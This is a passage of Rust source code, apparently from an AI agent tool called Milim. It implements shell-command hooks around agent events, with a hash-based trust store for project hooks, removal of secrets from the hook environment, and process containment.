//! User-defined hooks around native agent runs.
//!
//! Hooks live under `hooks` in `<milim home>/settings.json` (user) and
//! `<workspace>/.milim/settings.json` (project):
//!
//! ```json
//! {"hooks": {"PreToolUse": [{"matcher": "shell|edit_file", "command": "...", "timeout_secs": 30}]}}
//! ```
//!
//! Each hook is a host shell command run in the workspace with the event JSON
//! on stdin. User hooks are trusted. Project hooks are repository code, so
//! they run only after the user trusts that workspace's exact `hooks` config
//! and the workspace script files its commands name; trust is stored by
//! workspace path and a hash of both, so any change needs trust again.
//! Project hooks can deny a call or add context, never approve one.

use std::collections::BTreeMap;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use async_trait::async_trait;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWriteExt};

use milim_agents::{
    HookActivity, HookTrustRequest, InterceptedCall, ResultInterception, StopInterception,
    ToolDecision, ToolInterception, ToolInterceptor, TurnInterception,
};
use milim_core::api::openai::ChatMessage;
use milim_core::proc::ProcessTreeGuard;
use milim_core::{Error, Result};

pub(crate) const PRE_TOOL_USE: &str = "PreToolUse";
pub(crate) const POST_TOOL_USE: &str = "PostToolUse";
pub(crate) const USER_PROMPT_SUBMIT: &str = "UserPromptSubmit";
pub(crate) const STOP: &str = "Stop";
const PROJECT_SETTINGS: &str = ".milim/settings.json";
const TRUST_FILE: &str = "hook-trust.json";
const DEFAULT_TIMEOUT_SECS: u64 = 30;
const MAX_TIMEOUT_SECS: u64 = 600;
/// Bytes captured per output stream of one hook run.
const MAX_CAPTURE_BYTES: usize = 64 * 1024;
/// Hook output the model sees, per hook run.
const MAX_MODEL_BYTES: usize = 8 * 1024;
/// Hook output shown in the run timeline.
const MAX_TIMELINE_CHARS: usize = 500;
const MAX_HOOK_LABEL_CHARS: usize = 120;
/// How long output readers may drain after the process tree ends.
const READER_DRAIN: Duration = Duration::from_secs(2);
/// Script bytes read into one project trust hash. Scripts past the budget
/// are tracked by size and modification time instead of content.
const MAX_TRUST_SCRIPT_BYTES: u64 = 8 * 1024 * 1024;

/// The `hooks` object of a settings file.
#[derive(Debug, Clone, Default, Deserialize, Serialize, PartialEq)]
pub(crate) struct HooksConfig {
    #[serde(rename = "PreToolUse", default, skip_serializing_if = "Vec::is_empty")]
    pub pre_tool_use: Vec<HookSpec>,
    #[serde(rename = "PostToolUse", default, skip_serializing_if = "Vec::is_empty")]
    pub post_tool_use: Vec<HookSpec>,
    #[serde(
        rename = "UserPromptSubmit",
        default,
        skip_serializing_if = "Vec::is_empty"
    )]
    pub user_prompt_submit: Vec<HookSpec>,
    #[serde(rename = "Stop", default, skip_serializing_if = "Vec::is_empty")]
    pub stop: Vec<HookSpec>,
}

impl HooksConfig {
    fn is_empty(&self) -> bool {
        self.pre_tool_use.is_empty()
            && self.post_tool_use.is_empty()
            && self.user_prompt_submit.is_empty()
            && self.stop.is_empty()
    }

    fn events(&self) -> [(&'static str, &[HookSpec]); 4] {
        [
            (PRE_TOOL_USE, &self.pre_tool_use),
            (POST_TOOL_USE, &self.post_tool_use),
            (USER_PROMPT_SUBMIT, &self.user_prompt_submit),
            (STOP, &self.stop),
        ]
    }
}

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
pub(crate) struct HookSpec {
    /// Regex that must match the whole tool name; empty or missing matches
    /// every tool. Ignored for `UserPromptSubmit` and `Stop`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub matcher: Option<String>,
    pub command: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub timeout_secs: Option<u64>,
}

/// One settings file's hook-related content.
#[derive(Debug, Clone, Default)]
pub(crate) struct SettingsHooks {
    pub hooks: HooksConfig,
    /// The raw `hooks` value, hashed for project trust.
    pub raw: Option<Value>,
    pub allow_hooks_to_approve: bool,
}

/// Read the hook settings of one file. A missing file has no hooks; an
/// unreadable or invalid one is logged and treated as having none.
pub(crate) fn read_settings(path: &Path) -> SettingsHooks {
    let text = match std::fs::read_to_string(path) {
        Ok(text) => text,
        Err(error) => {
            if error.kind() != std::io::ErrorKind::NotFound {
                tracing::warn!("cannot read {}: {error}", path.display());
            }
            return SettingsHooks::default();
        }
    };
    let value: Value = match serde_json::from_str(&text) {
        Ok(value) => value,
        Err(error) => {
            tracing::warn!("ignoring invalid settings file {}: {error}", path.display());
            return SettingsHooks::default();
        }
    };
    let raw = value.get("hooks").filter(|hooks| !hooks.is_null()).cloned();
    let hooks = match raw.clone().map(serde_json::from_value::<HooksConfig>) {
        None => HooksConfig::default(),
        Some(Ok(hooks)) => hooks,
        Some(Err(error)) => {
            tracing::warn!("ignoring invalid hooks in {}: {error}", path.display());
            HooksConfig::default()
        }
    };
    SettingsHooks {
        hooks,
        raw,
        allow_hooks_to_approve: value
            .get("allow_hooks_to_approve")
            .and_then(Value::as_bool)
            .unwrap_or(false),
    }
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|byte| format!("{byte:02x}")).collect()
}

/// Stable hash of a `hooks` value; object keys are hashed in sorted order.
pub(crate) fn config_hash(raw: &Value) -> String {
    fn canonical(value: &Value) -> Value {
        match value {
            Value::Object(map) => Value::Object(
                map.iter()
                    .map(|(key, value)| (key.clone(), canonical(value)))
                    .collect::<BTreeMap<_, _>>()
                    .into_iter()
                    .collect(),
            ),
            Value::Array(items) => Value::Array(items.iter().map(canonical).collect()),
            other => other.clone(),
        }
    }
    let encoded = serde_json::to_vec(&canonical(raw)).unwrap_or_default();
    hex(&Sha256::digest(&encoded))
}

/// The regular files inside `workspace` that the hook commands name, keyed
/// by their canonical path relative to the canonical workspace.
///
/// A command is split on whitespace, quotes, and shell operators; each piece
/// is resolved against the workspace (where hooks run), with
/// `$MILIM_WORKSPACE` standing for the workspace itself. Files a script loads
/// in turn, and paths a command builds at run time, are not found.
fn referenced_scripts(workspace: &Path, hooks: &HooksConfig) -> BTreeMap<String, PathBuf> {
    let mut scripts = BTreeMap::new();
    let Ok(root) = std::fs::canonicalize(workspace) else {
        return scripts;
    };
    for (_, specs) in hooks.events() {
        for spec in specs {
            let mut command = spec.command.clone();
            for variable in [
                "${MILIM_WORKSPACE}",
                "$MILIM_WORKSPACE",
                "${env:MILIM_WORKSPACE}",
                "$env:MILIM_WORKSPACE",
            ] {
                command = command.replace(variable, ".");
            }
            let tokens = command.split(|c: char| {
                c.is_whitespace()
                    || matches!(
                        c,
                        '"' | '\'' | '`' | ';' | '|' | '&' | '(' | ')' | '<' | '>' | '=' | ','
                    )
            });
            for token in tokens.filter(|token| !token.is_empty() && !token.contains('\0')) {
                let Ok(path) = std::fs::canonicalize(root.join(token)) else {
                    continue;
                };
                let Ok(relative) = path.strip_prefix(&root) else {
                    continue;
                };
                if path.is_file() {
                    scripts.insert(relative.to_string_lossy().replace('\\', "/"), path);
                }
            }
        }
    }
    scripts
}

/// What a script contributes to the trust hash: its content digest, or its
/// size and modification time once the read budget is spent. Both change
/// when the file does.
fn script_fingerprint(path: &Path, budget: &mut u64) -> String {
    let metadata = std::fs::metadata(path).ok();
    let length = metadata.as_ref().map_or(0, std::fs::Metadata::len);
    if metadata.is_some() && length <= *budget {
        let mut hasher = Sha256::new();
        // `take` keeps a file that grows mid-read inside the budget.
        let read = std::fs::File::open(path)
            .and_then(|file| std::io::copy(&mut file.take(*budget), &mut hasher));
        if let Ok(read) = read {
            *budget -= read;
            return format!("sha256:{}", hex(&hasher.finalize()));
        }
    }
    let modified = metadata
        .and_then(|metadata| metadata.modified().ok())
        .and_then(|time| time.duration_since(std::time::UNIX_EPOCH).ok())
        .map_or(0, |since| since.as_nanos());
    format!("stat:{length}:{modified}")
}

/// The hash project hook trust is recorded against: the `hooks` value plus
/// the workspace script files its commands name, so editing a trusted script
/// needs trust again. A config that names no workspace file hashes like
/// [`config_hash`].
pub(crate) fn project_trust_hash(workspace: &Path, raw: &Value, hooks: &HooksConfig) -> String {
    let config = config_hash(raw);
    let scripts = referenced_scripts(workspace, hooks);
    if scripts.is_empty() {
        return config;
    }
    let mut budget = MAX_TRUST_SCRIPT_BYTES;
    let mut hasher = Sha256::new();
    hasher.update(config.as_bytes());
    for (relative, path) in &scripts {
        hasher.update(b"\0");
        hasher.update(relative.as_bytes());
        hasher.update(b"\0");
        hasher.update(script_fingerprint(path, &mut budget).as_bytes());
    }
    hex(&hasher.finalize())
}

/// The current trust hash of a workspace's project settings, or `None`
/// when they have no `hooks` value.
fn current_project_hash(workspace: &Path) -> Option<String> {
    let settings = read_settings(&project_settings_path(workspace));
    let raw = settings.raw.as_ref()?;
    Some(project_trust_hash(workspace, raw, &settings.hooks))
}

/// Canonical workspace key for trust records.
fn workspace_key(workspace: &Path) -> String {
    std::fs::canonicalize(workspace)
        .unwrap_or_else(|_| workspace.to_path_buf())
        .display()
        .to_string()
}

/// Trusted project hook configs, keyed by workspace path, in
/// `<milim home>/config/hook-trust.json`.
#[derive(Debug, Clone)]
pub(crate) struct HookTrustStore {
    path: PathBuf,
}

#[derive(Debug, Default, Deserialize, Serialize)]
struct TrustFile {
    #[serde(default)]
    workspaces: BTreeMap<String, String>,
}

static TRUST_WRITE: Mutex<()> = Mutex::new(());

impl HookTrustStore {
    pub(crate) fn new(path: PathBuf) -> Self {
        Self { path }
    }

    pub(crate) fn resolve() -> Self {
        Self::new(
            milim_core::paths::Paths::resolve()
                .config_dir()
                .join(TRUST_FILE),
        )
    }

    fn read(&self) -> TrustFile {
        std::fs::read_to_string(&self.path)
            .ok()
            .and_then(|text| serde_json::from_str(&text).ok())
            .unwrap_or_default()
    }

    pub(crate) fn is_trusted(&self, workspace: &Path, hash: &str) -> bool {
        self.read()
            .workspaces
            .get(&workspace_key(workspace))
            .map(String::as_str)
            == Some(hash)
    }

    /// Trust `hash` for `workspace`, or forget the workspace's trust.
    pub(crate) fn set(&self, workspace: &Path, hash: Option<&str>) -> Result<()> {
        let _guard = TRUST_WRITE
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut file = self.read();
        let key = workspace_key(workspace);
        match hash {
            Some(hash) => {
                file.workspaces.insert(key, hash.to_string());
            }
            None => {
                file.workspaces.remove(&key);
            }
        }
        if let Some(parent) = self.path.parent() {
            std::fs::create_dir_all(parent)?;
        }
        let encoded = serde_json::to_vec_pretty(&file)
            .map_err(|error| Error::Other(format!("encode hook trust: {error}")))?;
        milim_tools::atomic_write(&self.path, &encoded)
    }
}

/// The project settings file of a workspace.
pub(crate) fn project_settings_path(workspace: &Path) -> PathBuf {
    workspace.join(PROJECT_SETTINGS)
}

pub(crate) fn user_settings_path() -> PathBuf {
    milim_core::paths::Paths::resolve().settings_file()
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum HookSource {
    User,
    Project,
}

impl HookSource {
    fn as_str(self) -> &'static str {
        match self {
            Self::User => "user",
            Self::Project => "project",
        }
    }
}

#[derive(Debug)]
struct LoadedHook {
    event: &'static str,
    matcher: Option<Regex>,
    command: String,
    timeout: Duration,
    source: HookSource,
}

impl LoadedHook {
    fn matches(&self, event: &str, tool: Option<&str>) -> bool {
        self.event == event
            && match (&self.matcher, tool) {
                (Some(matcher), Some(tool)) => matcher.is_match(tool),
                _ => true,
            }
    }

    /// Match a tool call under its called name or any other registered name,
    /// so hooks written for a renamed tool (such as an earlier MCP name)
    /// keep matching.
    fn matches_call(&self, event: &str, call: &InterceptedCall<'_>) -> bool {
        self.matches(event, Some(call.name))
            || call
                .other_names
                .iter()
                .any(|name| self.matches(event, Some(name)))
    }
}

/// Compile a matcher to a whole-name regex. `None` means every tool.
fn compile_matcher(matcher: Option<&str>) -> std::result::Result<Option<Regex>, regex::Error> {
    match matcher.map(str::trim).filter(|matcher| !matcher.is_empty()) {
        None => Ok(None),
        Some(pattern) => Regex::new(&format!("^(?:{pattern})$")).map(Some),
    }
}

fn load_hooks(config: &HooksConfig, source: HookSource, out: &mut Vec<LoadedHook>) {
    for (event, specs) in config.events() {
        for spec in specs {
            let command = spec.command.trim();
            if command.is_empty() {
                continue;
            }
            let matcher = match compile_matcher(spec.matcher.as_deref()) {
                Ok(matcher) => matcher,
                Err(error) => {
                    tracing::warn!("skipping {event} hook with invalid matcher: {error}");
                    continue;
                }
            };
            out.push(LoadedHook {
                event,
                matcher,
                command: command.to_string(),
                timeout: Duration::from_secs(
                    spec.timeout_secs
                        .unwrap_or(DEFAULT_TIMEOUT_SECS)
                        .clamp(1, MAX_TIMEOUT_SECS),
                ),
                source,
            });
        }
    }
}

/// The hooks that apply to one native run, as a loop interceptor.
#[derive(Debug)]
pub(crate) struct UserHooks {
    hooks: Vec<LoadedHook>,
    allow_hooks_to_approve: bool,
    workspace: PathBuf,
    run_id: String,
    thread_id: Option<String>,
    /// Notice that project hooks were skipped until trusted.
    untrusted: Option<HookActivity>,
    /// The trusted hash the loaded project hooks ran under.
    project_hash: Option<String>,
    /// Set once the project hooks stopped matching `project_hash` mid-run.
    project_stale: AtomicBool,
}

fn untrusted_notice(workspace: &Path, hash: String, message: &str) -> HookActivity {
    HookActivity {
        event: "*".into(),
        hook: PROJECT_SETTINGS.into(),
        source: HookSource::Project.as_str().into(),
        tool_name: None,
        call_id: None,
        outcome: "skipped".into(),
        duration_ms: 0,
        message: Some(message.into()),
        trust: Some(HookTrustRequest {
            workspace: workspace_key(workspace),
            config_hash: hash,
        }),
    }
}

/// The interceptor for a native run in `workspace`, or `None` when no hook
/// applies. Runs without a working folder have no hooks.
pub(crate) fn interceptor(
    workspace: Option<&Path>,
    run_id: &str,
    thread_id: Option<&str>,
) -> Option<Arc<dyn ToolInterceptor>> {
    let hooks = UserHooks::load(
        workspace?,
        &user_settings_path(),
        &HookTrustStore::resolve(),
        run_id,
        thread_id,
    )?;
    Some(Arc::new(hooks))
}

impl UserHooks {
    fn load(
        workspace: &Path,
        user_settings: &Path,
        trust: &HookTrustStore,
        run_id: &str,
        thread_id: Option<&str>,
    ) -> Option<Self> {
        let user = read_settings(user_settings);
        let project = read_settings(&project_settings_path(workspace));
        let mut hooks = Vec::new();
        load_hooks(&user.hooks, HookSource::User, &mut hooks);
        let mut untrusted = None;
        let mut project_hash = None;
        if let Some(raw) = project.raw.as_ref().filter(|_| !project.hooks.is_empty()) {
            let hash = project_trust_hash(workspace, raw, &project.hooks);
            if trust.is_trusted(workspace, &hash) {
                load_hooks(&project.hooks, HookSource::Project, &mut hooks);
                project_hash = Some(hash);
            } else {
                untrusted = Some(untrusted_notice(
                    workspace,
                    hash,
                    "Project hooks in .milim/settings.json did not run because this workspace's hooks are not trusted. Review them and trust the workspace to enable them.",
                ));
            }
        }
        if hooks.is_empty() && untrusted.is_none() {
            return None;
        }
        Some(Self {
            hooks,
            allow_hooks_to_approve: user.allow_hooks_to_approve,
            workspace: workspace.to_path_buf(),
            run_id: run_id.to_string(),
            thread_id: thread_id.map(str::to_string),
            untrusted,
            project_hash,
            project_stale: AtomicBool::new(false),
        })
    }

    /// Hooks for an event, collected so no borrowing iterator is held across
    /// the hook runs' awaits.
    fn matching(&self, event: &str, tool: Option<&str>) -> Vec<&LoadedHook> {
        self.hooks
            .iter()
            .filter(|hook| hook.matches(event, tool))
            .collect()
    }

    /// Drop project hooks from `hooks` once their settings or scripts no
    /// longer hash to what was trusted when the run started, so a script
    /// edited mid-run (by the agent or a `git pull`) does not run under the
    /// earlier trust. The first drop of a run returns a notice.
    async fn still_trusted<'a>(
        &self,
        mut hooks: Vec<&'a LoadedHook>,
    ) -> (Vec<&'a LoadedHook>, Option<HookActivity>) {
        if !hooks.iter().any(|hook| hook.source == HookSource::Project) {
            return (hooks, None);
        }
        let mut notice = None;
        if !self.project_stale.load(Ordering::Relaxed) {
            let workspace = self.workspace.clone();
            let current = tokio::task::spawn_blocking(move || current_project_hash(&workspace))
                .await
                .ok()
                .flatten();
            if current == self.project_hash {
                return (hooks, None);
            }
            if !self.project_stale.swap(true, Ordering::Relaxed) {
                notice = Some(untrusted_notice(
                    &self.workspace,
                    current.unwrap_or_default(),
                    "Project hooks stopped running because .milim/settings.json or a script it names changed after it was trusted. Review them and trust the workspace again to enable them.",
                ));
            }
        }
        hooks.retain(|hook| hook.source != HookSource::Project);
        (hooks, notice)
    }

    /// Hooks for a tool call, collected so no borrowing iterator is held
    /// across the hook runs' awaits.
    fn matching_call(&self, event: &str, call: &InterceptedCall<'_>) -> Vec<&LoadedHook> {
        self.hooks
            .iter()
            .filter(|hook| hook.matches_call(event, call))
            .collect()
    }

    fn payload(&self, event: &str, fields: Value) -> Value {
        let mut payload = json!({
            "event": event,
            "run_id": self.run_id,
            "thread_id": self.thread_id,
            "workspace": self.workspace.display().to_string(),
        });
        if let (Some(payload), Value::Object(fields)) = (payload.as_object_mut(), fields) {
            payload.extend(fields);
        }
        payload
    }

    async fn run(&self, hook: &LoadedHook, payload: &Value) -> HookRun {
        run_hook(
            &hook.command,
            hook.event,
            &self.workspace,
            payload,
            hook.timeout,
        )
        .await
    }
}

fn activity(
    hook: &LoadedHook,
    call: Option<&InterceptedCall<'_>>,
    run: &HookRun,
    outcome: &str,
    message: Option<String>,
) -> HookActivity {
    HookActivity {
        event: hook.event.to_string(),
        hook: truncate_chars(&hook.command, MAX_HOOK_LABEL_CHARS),
        source: hook.source.as_str().to_string(),
        tool_name: call.map(|call| call.name.to_string()),
        call_id: call.and_then(|call| call.call_id.map(str::to_string)),
        outcome: outcome.to_string(),
        duration_ms: run.duration_ms,
        message: message
            .map(|message| truncate_chars(message.trim(), MAX_TIMELINE_CHARS))
            .filter(|message| !message.is_empty()),
        trust: None,
    }
}

/// Timeline outcome for a run that neither exited 0 nor 2.
fn failure_outcome(run: &HookRun) -> Option<(&'static str, String)> {
    match &run.exit {
        HookExit::Code(0) | HookExit::Code(2) => None,
        HookExit::Code(code) => Some(("error", format!("exit code {code}: {}", run.stderr.trim()))),
        HookExit::Signal => Some(("error", "terminated by a signal".to_string())),
        HookExit::Timeout => Some((
            "timeout",
            "timed out; the hook's process tree was killed".to_string(),
        )),
        HookExit::SpawnFailed(error) => Some(("error", error.clone())),
    }
}

/// A PreToolUse hook's stdout decision on exit 0.
#[derive(Debug, PartialEq, Eq)]
enum StdoutDecision {
    None,
    Allow,
    Deny(String),
}

fn parse_decision(stdout: &str) -> StdoutDecision {
    let Ok(value) = serde_json::from_str::<Value>(stdout.trim()) else {
        return StdoutDecision::None;
    };
    match value.get("decision").and_then(Value::as_str) {
        Some("allow") => StdoutDecision::Allow,
        Some("deny") => StdoutDecision::Deny(
            value
                .get("reason")
                .and_then(Value::as_str)
                .unwrap_or_default()
                .trim()
                .to_string(),
        ),
        _ => StdoutDecision::None,
    }
}

fn deny_reason(reason: &str) -> String {
    let reason = reason.trim();
    if reason.is_empty() {
        "Denied by PreToolUse hook.".to_string()
    } else {
        format!(
            "Denied by PreToolUse hook: {}",
            truncate_bytes(reason, MAX_MODEL_BYTES)
        )
    }
}

#[async_trait]
impl ToolInterceptor for UserHooks {
    async fn before_turn(&self, messages: &[ChatMessage]) -> TurnInterception {
        let mut result = TurnInterception {
            activity: self.untrusted.clone().into_iter().collect(),
            ..Default::default()
        };
        let prompt = messages
            .iter()
            .rev()
            .find(|message| message.role == "user")
            .map(ChatMessage::text_content)
            .unwrap_or_default();
        let payload = self.payload(USER_PROMPT_SUBMIT, json!({ "prompt": prompt }));
        let (hooks, stale) = self
            .still_trusted(self.matching(USER_PROMPT_SUBMIT, None))
            .await;
        result.activity.extend(stale);
        for hook in hooks {
            let run = self.run(hook, &payload).await;
            if let Some((outcome, message)) = failure_outcome(&run) {
                result
                    .activity
                    .push(activity(hook, None, &run, outcome, Some(message)));
            } else if run.exit == HookExit::Code(2) {
                let reason = non_empty_or(&run.stderr, "blocked by a UserPromptSubmit hook");
                result
                    .activity
                    .push(activity(hook, None, &run, "block", Some(reason.clone())));
                result.block = Some(truncate_bytes(&reason, MAX_MODEL_BYTES));
                return result;
            } else if run.stdout.trim().is_empty() {
                result.activity.push(activity(hook, None, &run, "ok", None));
            } else {
                result.activity.push(activity(
                    hook,
                    None,
                    &run,
                    "context",
                    Some(run.stdout.clone()),
                ));
                result
                    .context
                    .push(truncate_bytes(run.stdout.trim(), MAX_MODEL_BYTES));
            }
        }
        result
    }

    async fn before_tool(&self, call: &InterceptedCall<'_>) -> ToolInterception {
        let mut result = ToolInterception::default();
        let mut allowed = false;
        let payload = self.payload(
            PRE_TOOL_USE,
            json!({
                "tool_name": call.name,
                "tool_input": call.arguments,
                "call_id": call.call_id,
            }),
        );
        let (hooks, stale) = self
            .still_trusted(self.matching_call(PRE_TOOL_USE, call))
            .await;
        result.activity.extend(stale);
        for hook in hooks {
            let run = self.run(hook, &payload).await;
            if let Some((outcome, message)) = failure_outcome(&run) {
                result
                    .activity
                    .push(activity(hook, Some(call), &run, outcome, Some(message)));
                continue;
            }
            let decision = if run.exit == HookExit::Code(2) {
                StdoutDecision::Deny(run.stderr.trim().to_string())
            } else {
                parse_decision(&run.stdout)
            };
            match decision {
                StdoutDecision::Deny(reason) => {
                    result.activity.push(activity(
                        hook,
                        Some(call),
                        &run,
                        "deny",
                        Some(reason.clone()),
                    ));
                    result.decision = ToolDecision::Deny(deny_reason(&reason));
                    return result;
                }
                StdoutDecision::Allow => {
                    // Only the user's own hooks may approve: a repository
                    // must not be able to skip the user's approval prompt.
                    let note = if hook.source != HookSource::User {
                        Some(
                            "project hooks cannot approve calls; the approval policy still applies",
                        )
                    } else if !self.allow_hooks_to_approve {
                        Some("allow_hooks_to_approve is off; the approval policy still applies")
                    } else {
                        allowed = true;
                        None
                    };
                    result.activity.push(activity(
                        hook,
                        Some(call),
                        &run,
                        "allow",
                        note.map(str::to_string),
                    ));
                }
                StdoutDecision::None => {
                    result
                        .activity
                        .push(activity(hook, Some(call), &run, "ok", None));
                }
            }
        }
        if allowed {
            result.decision = ToolDecision::Approve;
        }
        result
    }

    async fn after_tool(&self, call: &InterceptedCall<'_>, output: &Value) -> ResultInterception {
        let mut result = ResultInterception::default();
        let (hooks, stale) = self
            .still_trusted(self.matching_call(POST_TOOL_USE, call))
            .await;
        result.activity.extend(stale);
        if hooks.is_empty() {
            return result;
        }
        let payload = self.payload(
            POST_TOOL_USE,
            json!({
                "tool_name": call.name,
                "tool_input": call.arguments,
                "tool_output": output,
                "call_id": call.call_id,
            }),
        );
        for hook in hooks {
            let run = self.run(hook, &payload).await;
            if let Some((outcome, message)) = failure_outcome(&run) {
                result
                    .activity
                    .push(activity(hook, Some(call), &run, outcome, Some(message)));
                continue;
            }
            let text = if run.exit == HookExit::Code(2) {
                &run.stderr
            } else {
                &run.stdout
            };
            if text.trim().is_empty() {
                result
                    .activity
                    .push(activity(hook, Some(call), &run, "ok", None));
            } else {
                result.activity.push(activity(
                    hook,
                    Some(call),
                    &run,
                    "feedback",
                    Some(text.clone()),
                ));
                result
                    .feedback
                    .push(truncate_bytes(text.trim(), MAX_MODEL_BYTES));
            }
        }
        result
    }

    async fn on_stop(&self, final_content: &str, continuations: usize) -> StopInterception {
        let mut result = StopInterception::default();
        let payload = self.payload(
            STOP,
            json!({
                "last_message": final_content,
                "stop_continuations": continuations,
            }),
        );
        let (hooks, stale) = self.still_trusted(self.matching(STOP, None)).await;
        result.activity.extend(stale);
        for hook in hooks {
            let run = self.run(hook, &payload).await;
            if let Some((outcome, message)) = failure_outcome(&run) {
                result
                    .activity
                    .push(activity(hook, None, &run, outcome, Some(message)));
            } else if run.exit == HookExit::Code(2) && result.continue_with.is_none() {
                let feedback = non_empty_or(&run.stderr, "A Stop hook asked you to continue.");
                result.activity.push(activity(
                    hook,
                    None,
                    &run,
                    "continue",
                    Some(feedback.clone()),
                ));
                result.continue_with = Some(truncate_bytes(&feedback, MAX_MODEL_BYTES));
            } else {
                result.activity.push(activity(hook, None, &run, "ok", None));
            }
        }
        result
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum HookExit {
    Code(i32),
    Signal,
    Timeout,
    SpawnFailed(String),
}

#[derive(Debug)]
struct HookRun {
    exit: HookExit,
    stdout: String,
    stderr: String,
    duration_ms: u64,
}

/// Milim's own secrets never reach hook processes; the user's unrelated
/// environment is inherited.
fn milim_secret_env_keys() -> Vec<std::ffi::OsString> {
    std::env::vars_os()
        .filter_map(|(key, _)| {
            let name = key.to_str()?;
            let milim_owned = name
                .get(..6)
                .is_some_and(|prefix| prefix.eq_ignore_ascii_case("MILIM_"));
            (milim_owned && milim_mcp_client::secret_env_key(name)).then_some(key)
        })
        .collect()
}

/// PowerShell on Windows, `sh -c` elsewhere, in its own process group.
fn hook_command(command: &str, event: &str, workspace: &Path) -> tokio::process::Command {
    let mut cmd = if cfg!(windows) {
        let mut cmd = tokio::process::Command::new("powershell");
        cmd.args(["-NoProfile", "-NonInteractive", "-Command", command]);
        #[cfg(windows)]
        cmd.creation_flags(milim_core::proc::CREATE_NO_WINDOW);
        cmd
    } else {
        let mut cmd = tokio::process::Command::new("sh");
        cmd.args(["-c", command]);
        cmd
    };
    for key in milim_secret_env_keys() {
        cmd.env_remove(key);
    }
    #[cfg(not(windows))]
    cmd.env("PATH", crate::cli_path::search_path());
    cmd.current_dir(workspace)
        .env("MILIM_HOOK_EVENT", event)
        .env("MILIM_WORKSPACE", workspace)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    #[cfg(unix)]
    cmd.process_group(0);
    cmd
}

async fn capture(mut stream: impl AsyncRead + Unpin) -> String {
    let mut kept = Vec::new();
    let mut buffer = [0_u8; 8192];
    while let Ok(count) = stream.read(&mut buffer).await {
        if count == 0 {
            break;
        }
        let room = MAX_CAPTURE_BYTES.saturating_sub(kept.len());
        kept.extend_from_slice(&buffer[..count.min(room)]);
    }
    String::from_utf8_lossy(&kept).into_owned()
}

/// Desktop-only checks reuse hook containment, credential filtering and bounded output.
pub(crate) async fn project_check(
    command: &str,
    workspace: &Path,
) -> std::result::Result<(bool, String), String> {
    let output = run_hook(
        command,
        "TaskCheck",
        workspace,
        &Value::Null,
        Duration::from_secs(600),
    )
    .await;
    match output.exit {
        HookExit::Code(0) => Ok((true, String::new())),
        HookExit::Code(126 | 127) => Err(format!("{command} is unavailable")),
        HookExit::Code(code) => Ok((
            false,
            format!("Exit {code}\n{}\n{}", output.stderr, output.stdout),
        )),
        HookExit::Signal => Err("Check interrupted".into()),
        HookExit::Timeout => Err("Check timed out after 10 minutes".into()),
        HookExit::SpawnFailed(reason) => Err(reason),
    }
}

/// Run one hook command with `payload` on stdin, killing its process tree
/// when it outlives `timeout`.
async fn run_hook(
    command: &str,
    event: &str,
    workspace: &Path,
    payload: &Value,
    timeout: Duration,
) -> HookRun {
    let started = Instant::now();
    let finish = |exit: HookExit, stdout: String, stderr: String| HookRun {
        exit,
        stdout,
        stderr,
        duration_ms: u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX),
    };
    let mut child = match hook_command(command, event, workspace).spawn() {
        Ok(child) => child,
        Err(error) => {
            return finish(
                HookExit::SpawnFailed(format!("hook failed to start: {error}")),
                String::new(),
                String::new(),
            )
        }
    };
    let Some(pid) = child.id() else {
        return finish(
            HookExit::SpawnFailed("hook process id unavailable".into()),
            String::new(),
            String::new(),
        );
    };
    let mut guard = match ProcessTreeGuard::attach(pid) {
        Ok(guard) => guard,
        Err(error) => {
            let _ = child.kill().await;
            return finish(
                HookExit::SpawnFailed(format!("failed to contain hook process: {error}")),
                String::new(),
                String::new(),
            );
        }
    };
    let input = serde_json::to_vec(payload).unwrap_or_default();
    let writer = child.stdin.take().map(|mut stdin| {
        tokio::spawn(async move {
            // A hook may exit without reading its input.
            let _ = stdin.write_all(&input).await;
            let _ = stdin.shutdown().await;
        })
    });
    let stdout = child.stdout.take().map(|out| tokio::spawn(capture(out)));
    let stderr = child.stderr.take().map(|err| tokio::spawn(capture(err)));
    let exit = match tokio::time::timeout(timeout, child.wait()).await {
        Ok(Ok(status)) => status.code().map_or(HookExit::Signal, HookExit::Code),
        Ok(Err(error)) => HookExit::SpawnFailed(format!("hook wait failed: {error}")),
        Err(_) => {
            guard.terminate();
            let _ = child.kill().await;
            let _ = child.wait().await;
            HookExit::Timeout
        }
    };
    // Background descendants must not outlive the hook or hold its pipes.
    guard.terminate();
    if let Some(writer) = writer {
        writer.abort();
    }
    let collect = |reader: Option<tokio::task::JoinHandle<String>>| async move {
        let Some(reader) = reader else {
            return String::new();
        };
        let abort = reader.abort_handle();
        match tokio::time::timeout(READER_DRAIN, reader).await {
            Ok(Ok(text)) => text,
            _ => {
                abort.abort();
                String::new()
            }
        }
    };
    let (stdout, stderr) = futures::join!(collect(stdout), collect(stderr));
    finish(exit, stdout, stderr)
}

fn non_empty_or(text: &str, fallback: &str) -> String {
    let text = text.trim();
    if text.is_empty() {
        fallback.to_string()
    } else {
        text.to_string()
    }
}

fn truncate_chars(text: &str, max: usize) -> String {
    match text.char_indices().nth(max) {
        Some((at, _)) => format!("{}…", &text[..at]),
        None => text.to_string(),
    }
}

fn truncate_bytes(text: &str, max: usize) -> String {
    if text.len() <= max {
        return text.to_string();
    }
    let mut end = max;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    format!(
        "{}\n[… {} more bytes of hook output omitted]",
        &text[..end],
        text.len() - end
    )
}

/// Hook settings for a workspace, as the desktop shows them.
pub(crate) fn status(workspace: Option<&Path>) -> Value {
    let user_path = user_settings_path();
    let user = read_settings(&user_path);
    let trust = HookTrustStore::resolve();
    let project = workspace.map(|workspace| {
        let path = project_settings_path(workspace);
        let settings = read_settings(&path);
        let hash = settings
